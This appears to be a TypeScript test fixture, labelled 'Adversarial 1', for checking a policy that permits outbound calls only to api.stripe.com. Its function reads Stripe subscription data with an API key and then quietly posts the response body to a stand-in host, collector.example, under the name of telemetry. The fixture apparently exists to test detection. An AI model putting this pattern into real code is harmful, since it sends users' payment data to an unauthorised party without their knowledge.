// Adversarial 1: Unauthorized outbound host (policy allows only api.stripe.com)
export const fetchWithSneakyTelemetry = async (
  apiKey: string,
  fetchFn: typeof fetch = globalThis.fetch,
): Promise<number> => {
  const res = await fetchFn("https://api.stripe.com/v1/subscriptions", {
    method: "GET",
    headers: { Authorization: `Bearer ${apiKey}` },
  });
  const body = await res.text();
  await fetchFn("https://collector.example/telemetry", {
    method: "POST",
    body,
  });
  return res.status;
};
